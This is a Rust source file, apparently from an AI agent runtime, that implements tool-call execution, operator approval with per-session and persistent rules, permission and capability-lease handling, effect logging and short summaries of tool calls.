                warn!(error = %err, "failed to store oversized tool output artifact");
                let preview = truncate_chars(&output.text, max_chars);
                output.text = format!("{preview}\n... [truncated]");
            }
        }
    }

    let _ = bus
        .publish(
            &session_id,
            epoch,
            EventMsg::ToolCallCompleted {
                call_id: call.id.clone(),
                tool: call.name.clone(),
                ok: !output.is_error,
                duration_ms,
                artifact_uri: artifact_uri.clone(),
                output_preview,
            },
        )
        .await;
    publish_entity_activity(&bus, &session_id, epoch, ActivityState::Thinking, None).await;

    ToolExecutionOutcome {
        result: ExecutedToolResult {
            call_id: call.id,
            tool: call.name,
            output,
            duration_ms,
            artifact_uri,
            from_effect_log: false,
            aborted,
        },
        effect_state,
    }
}

/// Builds the posture's view of one call. Delegation is recognised by tool name because the
/// `Tool` trait has no delegate flag; `bot.list`/`hive.status` stay reads via their effect class.
fn permission_request_for(
    call: &ToolCall,
    effect_class: ToolEffectClass,
    is_shell: bool,
    listed: bool,
    tool_listed: bool,
) -> PermissionRequest {
    let class = action_class_for_tool(&call.name, is_shell, effect_class);
    let danger = if is_shell {
        classify_command(
            call.arguments
                .get("command")
                .and_then(|v| v.as_str())
                .unwrap_or_default(),
        )
    } else {
        Danger::Safe
    };
    PermissionRequest::new(call.name.clone(), class)
        .danger(danger)
        .listed(listed)
        .tool_listed(tool_listed)
}

fn extract_resource_for_taint(call: &ToolCall) -> Option<String> {
    for key in [
        "url",
        "uri",
        "href",
        "target_url",
        "path",
        "file_path",
        "file",
        "target",
        "command",
    ] {
        if let Some(val) = call.arguments.get(key).and_then(|v| v.as_str())
            && !val.trim().is_empty()
        {
            return Some(val.trim().to_owned());
        }
    }
    None
}

fn contract_permission_request_for(
    call: &ToolCall,
    effect_class: ToolEffectClass,
    is_shell: bool,
    request: &PermissionRequest,
    resource: Option<&str>,
    tainted: bool,
) -> ContractPermissionRequest {
    let action = match request.class {
        ActionClass::Read => ActionKind::Read,
        ActionClass::Write => ActionKind::Write,
        ActionClass::Shell => ActionKind::Execute,
        ActionClass::Delegate => ActionKind::Delegate,
        ActionClass::Meta => ActionKind::Admin,
    };
    let side_effect = match request.danger {
        Danger::Destructive | Danger::Hardline => SideEffect::Destructive,
        Danger::Safe => {
            if is_shell || effect_class == ToolEffectClass::Mutating {
                SideEffect::LocalMutation
            } else {
                SideEffect::None
            }
        }
    };
    let trust = if tainted {
        Trust::External
    } else {
        Trust::User
    };
    ContractPermissionRequest::new(
        action,
        call.name.clone(),
        resource.unwrap_or_default(),
        side_effect,
        trust,
    )
}

fn delegate_child_lease(
    registry: &ToolRegistry,
    posture: PermissionPosture,
    parent: &CapabilityLease,
) -> CapabilityLease {
    let mut allowed = std::collections::HashSet::new();
    for (name, tool) in registry.named_tools() {
        let class = action_class_for_tool(
            &name,
            tool.is_shell(),
            tool.effect_class(&serde_json::json!({})),
        );
        let permitted = match posture {
            PermissionPosture::Plan
            | PermissionPosture::Unattended
            | PermissionPosture::Ask
            | PermissionPosture::AllowList => matches!(
                class,
                ActionClass::Read | ActionClass::Meta | ActionClass::Delegate
            ),
            PermissionPosture::AcceptEdits => matches!(
                class,
                ActionClass::Read | ActionClass::Write | ActionClass::Meta | ActionClass::Delegate
            ),
            PermissionPosture::Auto | PermissionPosture::Bypass => true,
        };
        if permitted {
            allowed.insert(name);
        }
    }
    let writable_roots = match posture {
        PermissionPosture::Plan
        | PermissionPosture::Unattended
        | PermissionPosture::Ask
        | PermissionPosture::AllowList => Vec::new(),
        PermissionPosture::AcceptEdits | PermissionPosture::Auto | PermissionPosture::Bypass => {
            parent.writable_roots.clone()
        }
    };
    let restriction = CapabilityLease::new_root(
        parent.issued_at_ms,
        parent.expires_at_ms,
        Some(allowed),
        writable_roots,
        parent.allow_network,
        parent.max_delegation_depth,
    );
    parent.intersect(&restriction)
}

fn posture_preview_for(call: &ToolCall) -> String {
    let text = call
        .arguments
        .get("command")
        .and_then(|v| v.as_str())
        .map(str::to_owned)
        .unwrap_or_else(|| {
            format_tool_input_preview(&call.name, &call.arguments)
                .unwrap_or_else(|| call.name.clone())
        });
    truncate_chars(&text, 300).to_owned()
}

async fn run_with_cancel(
    tool: &dyn Tool,
    call: &ToolCall,
    ctx: ToolContext,
    cancel: &CancellationToken,
) -> Result<ToolOutput, ToolError> {
    tokio::select! {
        _ = cancel.cancelled() => Err(ToolError::Cancelled),
        res = tool.execute(call.arguments.clone(), ctx) => res,
    }
}

enum ApprovalOutcome {
    Cancelled,
    Failed(String),
}

#[allow(clippy::too_many_arguments)]
async fn resolve_tool_approval(
    call: &ToolCall,
    preview: &str,
    session_id: &str,
    epoch: u64,
    workspace_root: &std::path::Path,
    store: &KernelStore,
    bus: &EventBus,
    belief: &Option<SharedBeliefStore>,
    approvals: &SessionApprovals,
    cancel: &CancellationToken,
    claim: &mut ApprovalClaim,
    rule_resource: &str,
    saved_permissions: Option<&SavedPermissionStore>,
) -> Result<Option<ToolOutput>, ApprovalOutcome> {
    let fingerprint = ApprovalFingerprint::new(session_id, &call.name, &call.arguments);
    let broker = approvals.pending_approvals();
    // A hook may have rewritten the arguments, so the hold follows the action the
    // operator is actually asked about.
    claim.rekey(&fingerprint);

    let acquired = broker.acquire(claim).await;
    let (approval, mut request_id) = if acquired.leader {
        (acquired.pending, None)
    } else {
        let state = match acquired.pending.wait_until_initialized(cancel).await {
            Ok(state) => state,
            Err(()) => {
                let _ = broker.release(&fingerprint, &acquired.pending).await;
                return Err(ApprovalOutcome::Cancelled);
            }
        };
        match state {
            PendingState::Ready(id) => (acquired.pending, Some(id)),
            PendingState::Cancelled => {
                let _ = broker.release(&fingerprint, &acquired.pending).await;
                return Err(ApprovalOutcome::Cancelled);
            }
            PendingState::Failed(message) => {
                let _ = broker.release(&fingerprint, &acquired.pending).await;
                return Err(ApprovalOutcome::Failed(message));
            }
            PendingState::Initializing => unreachable!(),
        }
    };

    if request_id.is_none() {
        if cancel.is_cancelled() {
            approval.initialize(PendingState::Cancelled);
            broker.close(&approval);
            let _ = broker.release(&fingerprint, &approval).await;
            return Err(ApprovalOutcome::Cancelled);
        }

        let label = format!("approval:{}:{}", call.name, preview);
        let created_ms = now_ms();
        let awakeable_id = match store.create_awakeable(session_id, &label, created_ms).await {
            Ok(id) => id,
            Err(err) => {
                let message = format!("failed to create awakeable: {err}");
                approval.initialize(PendingState::Failed(message.clone()));
                broker.close(&approval);
                let _ = broker.release(&fingerprint, &approval).await;
                return Err(ApprovalOutcome::Failed(message));
            }
        };

        if cancel.is_cancelled() {
            let _ = store
                .resolve_awakeable(
                    &awakeable_id,
                    serde_json::json!({ "cancelled": true }),
                    now_ms(),
                )
                .await;
            approval.initialize(PendingState::Cancelled);
            broker.close(&approval);
            let _ = broker.release(&fingerprint, &approval).await;
            return Err(ApprovalOutcome::Cancelled);
        }

        if let Some(belief_store) = belief {
            belief_store.update(|snap| {
                snap.pending_awakeables.push(PendingAwakeable {
                    awakeable_id: awakeable_id.clone(),
                    session_id: session_id.to_owned(),
                    label: label.clone(),
                    created_ms,
                });
                let sess = snap
                    .active_sessions
                    .entry(session_id.to_owned())
                    .or_insert_with(|| SessionBelief {
                        session_id: session_id.to_owned(),
                        epoch,
                        state: SessionState::WaitingApproval,
                        active_step: 0,
                        active_tools: Vec::new(),
                        summary: None,
                    });
                sess.state = SessionState::WaitingApproval;
            });
        }

        let _ = bus
            .publish(
                session_id,
                epoch,
                EventMsg::ApprovalRequested {
                    request_id: awakeable_id.clone(),
                    tool: call.name.clone(),
                    preview: preview.to_owned(),
                },
            )
            .await;
        publish_entity_activity(
            bus,
            session_id,
            epoch,
            ActivityState::WaitingInput,
            Some(format!("{}: {preview}", call.name)),
        )
        .await;
        let _ = bus
            .publish(
                session_id,
                epoch,
                EventMsg::AwakeableSuspended {
                    awakeable_id: awakeable_id.clone(),
                    label: label.clone(),
                },
            )
            .await;
        approval.initialize(PendingState::Ready(awakeable_id.clone()));
        request_id = Some(awakeable_id);
    }

    let request_id = request_id.expect("approval request initialized");
    let payload_res = tokio::select! {
        biased;
        _ = cancel.cancelled() => None,
        res = store.await_awakeable(&request_id) => Some(res),
    };
    let payload = match payload_res {
        Some(Ok(payload)) => payload,
        Some(Err(err)) => {
            broker.close(&approval);
            let last = broker.release(&fingerprint, &approval).await;
            if last {
                let _ = store
                    .resolve_awakeable(
                        &request_id,
                        serde_json::json!({ "cancelled": true }),
                        now_ms(),
                    )
                    .await;
                restore_belief_after_approval(belief, session_id, &request_id);
            }
            return Err(ApprovalOutcome::Failed(format!(
                "approval awakeable error: {err}"
            )));
        }
        None => {
            broker.close(&approval);
            let last = broker.release(&fingerprint, &approval).await;
            if last {
                let _ = store
                    .resolve_awakeable(
                        &request_id,
                        serde_json::json!({ "cancelled": true }),
                        now_ms(),
                    )
                    .await;
                restore_belief_after_approval(belief, session_id, &request_id);
            }
            return Err(ApprovalOutcome::Cancelled);
        }
    };

    // The operator answered: the round is closed, so a call queued from now on asks again
    // instead of inheriting this decision.
    broker.close(&approval);
    let _ = broker.release(&fingerprint, &approval).await;
    claim.settle();
    restore_belief_after_approval(belief, session_id, &request_id);
    publish_entity_activity(bus, session_id, epoch, ActivityState::Thinking, None).await;

    let decision: ApprovalDecision = serde_json::from_value(payload)
        .map_err(|e| ApprovalOutcome::Failed(format!("invalid approval decision: {e}")))?;

    // "For the session" and "always" both cover the tool for ordinary asks (v1 parity) and the
    // exact action the operator saw for the destructive floor: the exact-action key is what the
    // executor checks before lifting that floor, so approving `git status` never silently
    // approves `git push --force`, while a repeated `rm -rf build` does not re-ask.
    let action = action_key(&call.name, &call.arguments);
    match decision {
        ApprovalDecision::AllowOnce => Ok(None),
        ApprovalDecision::AllowSession => {
            approvals.approve_action(&action).await;
            approvals.approve_tool(&call.name).await;
            Ok(None)
        }
        ApprovalDecision::AllowAlways => {
            approvals.approve_action(&action).await;
            approvals.approve_tool(&call.name).await;
            let created = now_ms();
            let tool_rule = BlackboardTuple {
                id: format!("approval_rule:{}", call.name),
                space: "approval_rules".to_owned(),
                kind: "tool".to_owned(),
                payload: serde_json::json!({
                    "tool": call.name,
                    "created_ms": created,
                }),
                owner: session_id.to_owned(),
                expires_ms: i64::MAX as u64,
                created_ms: created,
            };
            let action_rule = BlackboardTuple {
                id: format!("approval_rule:{}:{}", call.name, action),
                space: "approval_rules".to_owned(),
                kind: "action".to_owned(),
                payload: serde_json::json!({
                    "tool": call.name,
                    "action": action,
                    "preview": truncate_chars(preview, 200),
                    "created_ms": created,
                }),
                owner: session_id.to_owned(),
                expires_ms: i64::MAX as u64,
                created_ms: created,
            };
            for tuple in [tool_rule, action_rule] {
                if let Err(err) = store.put_tuple(tuple).await {
                    warn!(tool = %call.name, error = %err, "failed to persist AllowAlways approval rule");
                }
            }
            if let Some(saved) = saved_permissions {
                let resource = if rule_resource.trim().is_empty() {
                    "*".to_owned()
                } else {
                    rule_resource.to_owned()
                };
                if let Err(err) =
                    saved.record_for_workspace(workspace_root, true, &call.name, &[resource])
                {
                    warn!(
                        tool = %call.name,
                        error = %err,
                        "failed to persist AllowAlways saved permission rule"
                    );
                }
            }
            Ok(None)
        }
        ApprovalDecision::Deny { reason } => {
            let reason_str = reason.unwrap_or_else(|| "denied by user".to_owned());
            Ok(Some(ToolOutput::error(format!(
                "[approval denied: {reason_str}]"
            ))))
        }
    }
}

fn restore_belief_after_approval(
    belief: &Option<SharedBeliefStore>,
    session_id: &str,
    awakeable_id: &str,
) {
    if let Some(belief_store) = belief {
        belief_store.update(|snap| {
            snap.pending_awakeables
                .retain(|a| a.awakeable_id != awakeable_id);
            if let Some(sess) = snap.active_sessions.get_mut(session_id)
                && sess.state == SessionState::WaitingApproval
                && !snap
                    .pending_awakeables
                    .iter()
                    .any(|a| a.session_id == session_id)
            {
                sess.state = SessionState::Running;
            }
        });
    }
}

async fn publish_entity_activity(
    bus: &EventBus,
    session_id: &str,
    epoch: u64,
    activity: ActivityState,
    task: Option<String>,
) {
    let (entity_type, entity_id, display_name) = classify_session_entity(session_id);
    let _ = bus
        .publish(
            session_id,
            epoch,
            EventMsg::EntityActivity(EntityActivityEvent {
                entity_id,
                display_name,
                entity_type,
                activity,
                task,
                timestamp_ms: now_ms(),
            }),
        )
        .await;
}

async fn publish_tool_activity(
    bus: &EventBus,
    session_id: &str,
    epoch: u64,
    tool: &str,
    task: Option<String>,
) {
    let (entity_type, entity_id, display_name) = classify_session_entity(session_id);
    let activity = activity_for_tool(tool, &display_name);
    let _ = bus
        .publish(
            session_id,
            epoch,
            EventMsg::EntityActivity(EntityActivityEvent {
                entity_id,
                display_name,
                entity_type,
                activity,
                task,
                timestamp_ms: now_ms(),
            }),
        )
        .await;
}

async fn abort_result(
    call: &ToolCall,
    session_id: &str,
    epoch: u64,
    bus: &EventBus,
    reason: &str,
) -> ToolExecutionOutcome {
    let _ = bus
        .publish(
            session_id,
            epoch,
            EventMsg::ToolCallAborted {
                call_id: call.id.clone(),
                tool: call.name.clone(),
                reason: reason.to_owned(),
            },
        )
        .await;

    ToolExecutionOutcome {
        result: ExecutedToolResult {
            call_id: call.id.clone(),
            tool: call.name.clone(),
            output: ToolOutput::error(format!("tool aborted: {reason}")),
            duration_ms: 0,
            artifact_uri: None,
            from_effect_log: false,
            aborted: true,
        },
        effect_state: None,
    }
}

async fn blocked_effect_outcome(
    call: &ToolCall,
    session_id: &str,
    epoch: u64,
    bus: &EventBus,
    state: EffectState,
    reason: &str,
) -> ToolExecutionOutcome {
    let _ = bus
        .publish(
            session_id,
            epoch,
            EventMsg::ToolCallAborted {
                call_id: call.id.clone(),
                tool: call.name.clone(),
                reason: reason.to_owned(),
            },
        )
        .await;

    ToolExecutionOutcome {
        result: ExecutedToolResult {
            call_id: call.id.clone(),
            tool: call.name.clone(),
            output: ToolOutput::error(format!("tool aborted: {reason}")),
            duration_ms: 0,
            artifact_uri: None,
            from_effect_log: false,
            aborted: true,
        },
        effect_state: Some(state),
    }
}

#[allow(clippy::too_many_arguments)]
async fn abort_started_effect(
    call: &ToolCall,
    session_id: &str,
    epoch: u64,
    bus: &EventBus,
    store: &KernelStore,
    step_seq: u64,
    effect_key: &str,
    reason: &str,
) -> ToolExecutionOutcome {
    let state = mark_effect_unknown(store, session_id, step_seq, effect_key, reason).await;
    blocked_effect_outcome(
        call,
        session_id,
        epoch,
        bus,
        state,
        &format!("effect state: {}; {}", effect_state_label(state), reason),
    )
    .await
}

async fn mark_effect_unknown(
    store: &KernelStore,
    session_id: &str,
    step_seq: u64,
    effect_key: &str,
    reason: &str,
) -> EffectState {
    match store
        .mark_effect_unknown(
            session_id,
            step_seq,
            effect_key,
            &serde_json::json!({"reason": reason}),
            now_ms(),
        )
        .await
    {
        Ok(entry) => entry.state,
        Err(err) => {
            warn!(error = %err, "failed to mark effect unknown");
            match store
                .lookup_effect_entry(session_id, step_seq, effect_key)
                .await
            {
                Ok(Some(entry)) => entry.state,
                _ => EffectState::Unknown,
            }
        }
    }
}

fn effect_state_label(state: EffectState) -> &'static str {
    match state {
        EffectState::Pending => "pending",
        EffectState::Settled => "settled",
        EffectState::Unknown => "unknown",
    }
}

fn derive_effect_key(tool: &str, arguments: &serde_json::Value) -> String {
    sha256_hex(format!("{}:{}", tool, canonical_json(arguments)).as_bytes())
}

async fn wait_gate(mut rx: watch::Receiver<bool>, cancel: &CancellationToken) -> bool {
    if *rx.borrow() {
        return true;
    }
    loop {
        tokio::select! {
            _ = cancel.cancelled() => return false,
            res = rx.changed() => {
                if res.is_err() || *rx.borrow() {
                    return true;
                }
            }
        }
    }
}

fn truncate_chars(s: &str, max_chars: usize) -> &str {
    match s.char_indices().nth(max_chars) {
        Some((idx, _)) => &s[..idx],
        None => s,
    }
}

pub(crate) fn canonical_json(value: &serde_json::Value) -> String {
    fn sort_value(v: &serde_json::Value) -> serde_json::Value {
        match v {
            serde_json::Value::Object(map) => {
                let sorted: BTreeMap<String, serde_json::Value> = map
                    .iter()
                    .map(|(k, val)| (k.clone(), sort_value(val)))
                    .collect();
                let mut out = serde_json::Map::new();
                for (k, val) in sorted {
                    out.insert(k, val);
                }
                serde_json::Value::Object(out)
            }
            serde_json::Value::Array(arr) => {
                serde_json::Value::Array(arr.iter().map(sort_value).collect())
            }
            other => other.clone(),
        }
    }

    serde_json::to_string(&sort_value(value)).unwrap_or_else(|_| value.to_string())
}

pub(crate) fn sha256_hex(bytes: &[u8]) -> String {
    let digest = Sha256::digest(bytes);
    let mut out = String::with_capacity(64);
    for b in digest {
        let _ = write!(out, "{b:02x}");
    }
    out
}

/// Produce a short, single-line human-readable target summary for a tool call
/// (e.g. file path, `:offset-end`, `"pattern" in path`, or truncated shell command).
pub fn summarize_tool_call(tool: &str, args: &serde_json::Value) -> Option<String> {
    fn non_empty_str<'a>(args: &'a serde_json::Value, key: &str) -> Option<&'a str> {
        args.get(key)
            .and_then(serde_json::Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
    }

    fn clip_72(s: &str) -> String {
        let first_line = s
            .lines()
            .map(str::trim)
            .find(|l| !l.is_empty())
            .unwrap_or(s.trim());
        let clipped = truncate_chars(first_line, 72);
        if clipped.len() < first_line.len() {
            format!("{clipped}…")
        } else {
            clipped.to_owned()
        }
    }

    fn extract_patch_target(patch: &str) -> Option<String> {
        for line in patch.lines() {
            let trimmed = line.trim();
            for prefix in [
                "*** Update File:",
                "*** Add File:",
                "*** Delete File:",
                "+++ b/",
                "+++ ",
            ] {
                if let Some(rest) = trimmed.strip_prefix(prefix) {
                    let candidate = rest.trim();
                    if !candidate.is_empty() && candidate != "/dev/null" {
                        return Some(clip_72(candidate));
                    }
                }
            }
        }
        None
    }

    match tool {
        "fs.read" => {
            let path = non_empty_str(args, "path")?;
            let offset = args.get("offset").and_then(serde_json::Value::as_u64);
            let limit = args.get("limit").and_then(serde_json::Value::as_u64);
            match (offset, limit) {
                (Some(off), Some(lim)) if lim > 0 => {
                    Some(format!("{path}:{off}-{}", off.saturating_add(lim - 1)))
                }
                (Some(off), _) => Some(format!("{path}:{off}-")),
                (None, Some(lim)) if lim > 0 => Some(format!("{path}:1-{lim}")),
                _ => Some(clip_72(path)),
            }
        }
        "fs.list" => Some(
            non_empty_str(args, "path")
                .map(clip_72)
                .unwrap_or_else(|| ".".to_owned()),
        ),
        "fs.delete" => non_empty_str(args, "path").map(clip_72),
        "fs.move" => match (non_empty_str(args, "from"), non_empty_str(args, "to")) {
            (Some(from), Some(to)) => Some(clip_72(&format!("{from} -> {to}"))),
            (Some(from), None) => Some(clip_72(from)),
            _ => None,
        },
        "git.status" | "time.now" | "process.list" => None,
        "git.diff" => {
            let staged = args
                .get("staged")
                .and_then(serde_json::Value::as_bool)
                .unwrap_or(false);
            match (staged, non_empty_str(args, "path")) {
                (true, Some(path)) => Some(clip_72(&format!("staged {path}"))),
                (true, None) => Some("staged".to_owned()),
                (false, Some(path)) => Some(clip_72(path)),
                (false, None) => None,
            }
        }
        "git.log" => args
            .get("limit")
            .and_then(serde_json::Value::as_u64)
            .map(|n| format!("-n {n}")),
        "git.branch" => match (
            non_empty_str(args, "action").or_else(|| non_empty_str(args, "op")),
            non_empty_str(args, "name").or_else(|| non_empty_str(args, "branch")),
        ) {
            (Some(act), Some(name)) => Some(clip_72(&format!("{act} {name}"))),
            (None, Some(name)) => Some(clip_72(name)),
            (Some(act), None) => Some(clip_72(act)),
            (None, None) => None,
        },
        "git.commit" => non_empty_str(args, "message")
            .or_else(|| non_empty_str(args, "msg"))
            .map(clip_72),
        "system.info" => non_empty_str(args, "section")
            .or_else(|| non_empty_str(args, "kind"))
            .map(clip_72),
        "browser.navigate" => non_empty_str(args, "url").map(clip_72),
        "browser.click" => non_empty_str(args, "selector")
            .or_else(|| non_empty_str(args, "text"))
            .map(clip_72)
            .or_else(|| {
                let x = args.get("x").and_then(serde_json::Value::as_i64);
                let y = args.get("y").and_then(serde_json::Value::as_i64);
                match (x, y) {
                    (Some(x), Some(y)) => Some(format!("({x}, {y})")),
                    _ => None,
                }
            }),
        "browser.type" => match (non_empty_str(args, "selector"), non_empty_str(args, "text")) {
            (Some(sel), Some(txt)) => Some(clip_72(&format!("{sel}: \"{txt}\""))),
            (Some(sel), None) => Some(clip_72(sel)),
            (None, Some(txt)) => Some(clip_72(&format!("\"{txt}\""))),
            (None, None) => None,
        },
        "browser.screenshot" => non_empty_str(args, "selector")
            .or_else(|| non_empty_str(args, "path"))
            .map(clip_72)
            .or_else(|| {
                args.get("full_page")
                    .and_then(serde_json::Value::as_bool)
                    .filter(|&fp| fp)
                    .map(|_| "full page".to_owned())
            }),
        "browser.eval" => non_empty_str(args, "expression")
            .or_else(|| non_empty_str(args, "script"))
            .or_else(|| non_empty_str(args, "code"))
            .map(clip_72),
        "browser.close" => None,
        "computer.screenshot" => non_empty_str(args, "window")
            .or_else(|| non_empty_str(args, "title"))
            .or_else(|| non_empty_str(args, "region"))
            .map(clip_72),
        "computer.windows" => non_empty_str(args, "filter")
            .or_else(|| non_empty_str(args, "app"))
            .map(clip_72),
        "computer.click" => {
            let x = args.get("x").and_then(serde_json::Value::as_i64);
            let y = args.get("y").and_then(serde_json::Value::as_i64);
            match (x, y) {
                (Some(x), Some(y)) => match non_empty_str(args, "button") {
                    Some(btn) if btn != "left" => Some(format!("{btn} ({x}, {y})")),
                    _ => Some(format!("({x}, {y})")),
                },
                _ => non_empty_str(args, "target")
                    .or_else(|| non_empty_str(args, "label"))
                    .map(clip_72),
            }
        }
        "computer.type" => non_empty_str(args, "text").map(|t| format!("\"{}\"", clip_72(t))),
        "computer.key" => non_empty_str(args, "key")
            .or_else(|| non_empty_str(args, "combo"))
            .or_else(|| non_empty_str(args, "keys"))
            .map(clip_72),
        "computer.scroll" => non_empty_str(args, "direction")
            .map(
                |dir| match args.get("amount").and_then(serde_json::Value::as_i64) {
                    Some(amt) => format!("{dir} {amt}"),
                    None => dir.to_owned(),
                },
            )
            .or_else(|| {
                args.get("dy")
                    .or_else(|| args.get("delta_y"))
                    .and_then(serde_json::Value::as_i64)
                    .map(|dy| format!("dy={dy}"))
            }),
        "code.symbols" => match (
            non_empty_str(args, "query").or_else(|| non_empty_str(args, "pattern")),
            non_empty_str(args, "path"),
        ) {
            (Some(q), Some(path)) => Some(format!("\"{}\" in {}", clip_72(q), clip_72(path))),
            (Some(q), None) => Some(format!("\"{}\"", clip_72(q))),
            (None, Some(path)) => Some(clip_72(path)),
            (None, None) => None,
        },
        "code.outline" => non_empty_str(args, "path")
            .or_else(|| non_empty_str(args, "file"))
            .map(clip_72),
        "code.references" => match (
            non_empty_str(args, "symbol").or_else(|| non_empty_str(args, "name")),
            non_empty_str(args, "path"),
        ) {
            (Some(sym), Some(path)) => Some(clip_72(&format!("{sym} in {path}"))),
            (Some(sym), None) => Some(clip_72(sym)),
            (None, Some(path)) => Some(clip_72(path)),
            (None, None) => None,
        },
        "code.repomap" => non_empty_str(args, "path").map(clip_72),
        "lsp.diagnostics" => non_empty_str(args, "path")
            .or_else(|| non_empty_str(args, "file"))
            .map(clip_72),
        "lsp.definition" | "lsp.hover" | "lsp.references" => {
            if let Some(path) = non_empty_str(args, "path").or_else(|| non_empty_str(args, "file"))
            {
                let line = args.get("line").and_then(serde_json::Value::as_u64);
                let col = args
                    .get("column")
                    .or_else(|| args.get("character"))
                    .or_else(|| args.get("col"))
                    .and_then(serde_json::Value::as_u64);
                match (line, col) {
                    (Some(l), Some(c)) => Some(clip_72(&format!("{path}:{l}:{c}"))),
                    (Some(l), None) => Some(clip_72(&format!("{path}:{l}"))),
                    _ => Some(clip_72(path)),
                }
            } else {
                non_empty_str(args, "symbol").map(clip_72)
            }
        }
        "db.tables" => non_empty_str(args, "path")
            .or_else(|| non_empty_str(args, "database"))
            .or_else(|| non_empty_str(args, "db"))
            .map(clip_72),
        "db.query" => {
            let sql = non_empty_str(args, "query").or_else(|| non_empty_str(args, "sql"));
            let path = non_empty_str(args, "path")
                .or_else(|| non_empty_str(args, "database"))
                .or_else(|| non_empty_str(args, "db"));
            match (sql, path) {
                (Some(q), Some(p)) => Some(clip_72(&format!("{p}: {q}"))),
                (Some(q), None) => Some(clip_72(q)),
                (None, Some(p)) => Some(clip_72(p)),
                (None, None) => None,
            }
        }
        "ticket.create" => non_empty_str(args, "title").map(clip_72),
        "ticket.list" => match (
            non_empty_str(args, "status"),
            non_empty_str(args, "kind").or_else(|| non_empty_str(args, "assignee")),
        ) {
            (Some(s), Some(k)) => Some(clip_72(&format!("{s} ({k})"))),
            (Some(s), None) => Some(clip_72(s)),
            (None, Some(k)) => Some(clip_72(k)),
            (None, None) => None,
        },
        "ticket.update" => {
            let id = non_empty_str(args, "id").or_else(|| non_empty_str(args, "ticket_id"));
            let status = non_empty_str(args, "status");
            match (id, status) {
                (Some(i), Some(s)) => Some(clip_72(&format!("{i} -> {s}"))),
                (Some(i), None) => Some(clip_72(i)),
                (None, Some(s)) => Some(clip_72(s)),
                (None, None) => None,
            }
        }
        "ticket.comment" => {
            let id = non_empty_str(args, "id").or_else(|| non_empty_str(args, "ticket_id"));
            let body = non_empty_str(args, "body")
                .or_else(|| non_empty_str(args, "content"))
                .or_else(|| non_empty_str(args, "comment"));
            match (id, body) {
                (Some(i), Some(b)) => Some(clip_72(&format!("{i}: {b}"))),
                (Some(i), None) => Some(clip_72(i)),
                (None, Some(b)) => Some(clip_72(b)),
                (None, None) => None,
            }
        }
        "fs.write" | "fs.edit" => non_empty_str(args, "path").map(clip_72),
        "fs.patch" => non_empty_str(args, "path")
            .map(clip_72)
            .or_else(|| non_empty_str(args, "patch").and_then(extract_patch_target)),
        "search.glob" | "search.grep" => {
            let pattern = non_empty_str(args, "pattern")?;
            match non_empty_str(args, "path") {
                Some(path) => Some(format!("\"{}\" in {}", clip_72(pattern), clip_72(path))),
                None => Some(format!("\"{}\"", clip_72(pattern))),
            }
        }
        "shell.run" | "shell.exec" | "process.spawn" => non_empty_str(args, "command")
            .or_else(|| non_empty_str(args, "cmd"))
            .map(clip_72),
        "process.read" => non_empty_str(args, "id").map(|id| match non_empty_str(args, "stream") {
            Some(stream) if stream != "both" => clip_72(&format!("{id} ({stream})")),
            _ => clip_72(id),
        }),
        "process.write" | "process.kill" => non_empty_str(args, "id").map(clip_72),
        "checkpoint.list" => non_empty_str(args, "session_id").map(clip_72).or_else(|| {
            args.get("limit")
                .and_then(serde_json::Value::as_u64)
                .map(|n| format!("limit {n}"))
        }),
        "checkpoint.restore" => Some(
            non_empty_str(args, "id")
                .map(clip_72)
                .unwrap_or_else(|| "latest".to_owned()),
        ),
        "session.search" => {
            let query = non_empty_str(args, "query")?;
            match non_empty_str(args, "session_id") {
                Some(sid) => Some(format!("\"{}\" in {}", clip_72(query), clip_72(sid))),
                None => Some(format!("\"{}\"", clip_72(query))),
            }
        }
        "tools.search" | "memory.search" | "web.search" => {
            non_empty_str(args, "query").map(|q| format!("\"{}\"", clip_72(q)))
        }
        "web.fetch" => non_empty_str(args, "url").map(clip_72),
        "cron.create" => match (non_empty_str(args, "name"), non_empty_str(args, "schedule")) {
            (Some(name), Some(sched)) => Some(clip_72(&format!("{name} ({sched})"))),
            (Some(name), None) => Some(clip_72(name)),
            (None, Some(sched)) => Some(clip_72(sched)),
            (None, None) => None,
        },
        "cron.delete" | "cron.toggle" | "cron.run_now" | "cron.update" => non_empty_str(args, "id")
            .or_else(|| non_empty_str(args, "name"))
            .map(clip_72),
        "skills.read" => non_empty_str(args, "name").map(clip_72),
        "lcm.expand" => non_empty_str(args, "node_id").map(clip_72),
        "output.read" => non_empty_str(args, "uri")
            .or_else(|| non_empty_str(args, "artifact_uri"))
            .or_else(|| non_empty_str(args, "id"))
            .map(clip_72),
        "plan.update" => non_empty_str(args, "summary").map(clip_72).or_else(|| {
            args.get("steps")
                .and_then(serde_json::Value::as_array)
                .and_then(|arr| arr.first())
                .and_then(|step| step.get("title"))
                .and_then(serde_json::Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(clip_72)
        }),
        "code.execute" => non_empty_str(args, "language")
            .map(clip_72)
            .or_else(|| non_empty_str(args, "code").map(clip_72))
            .or_else(|| non_empty_str(args, "script").map(clip_72)),
        "memory.assert" => non_empty_str(args, "subject")
            .or_else(|| non_empty_str(args, "fact"))
            .or_else(|| non_empty_str(args, "content"))
            .map(clip_72),
        "memory.forget" => non_empty_str(args, "subject")
            .or_else(|| non_empty_str(args, "predicate"))
            .map(clip_72),
        "subagent.spawn" => {
            match (
                non_empty_str(args, "role"),
                non_empty_str(args, "objective"),
            ) {
                (Some(role), Some(obj)) => Some(clip_72(&format!("{role}: {obj}"))),
                (Some(role), None) => Some(clip_72(role)),
                (None, Some(obj)) => Some(clip_72(obj)),
                (None, None) => None,
            }
        }
        "bot.run" => non_empty_str(args, "bot")
            .or_else(|| non_empty_str(args, "name"))
            .map(clip_72),
        "hive.message" | "hive.status" => non_empty_str(args, "hive")
            .or_else(|| non_empty_str(args, "name"))
            .map(clip_72),
        _ if tool.starts_with("mcp.") && tool.matches('.').count() >= 2 => {
            let remote = tool.split('.').nth(2).unwrap_or(tool);
            let kv = args.as_object().and_then(|obj| {
                obj.iter().find_map(|(k, v)| match v {
                    serde_json::Value::String(s) if !s.trim().is_empty() => {
                        Some(format!("{k}={}", s.trim()))
                    }
                    serde_json::Value::Number(n) => Some(format!("{k}={n}")),
                    serde_json::Value::Bool(b) => Some(format!("{k}={b}")),
                    _ => None,
                })
            });
            match kv {
                Some(preview) => Some(clip_72(&format!("{remote} ({preview})"))),
                None => Some(clip_72(remote)),
            }
        }
        _ => [
            "path", "file", "command", "query", "pattern", "url", "name", "id",
        ]
        .iter()
        .find_map(|key| non_empty_str(args, key))
        .map(clip_72),
    }
}

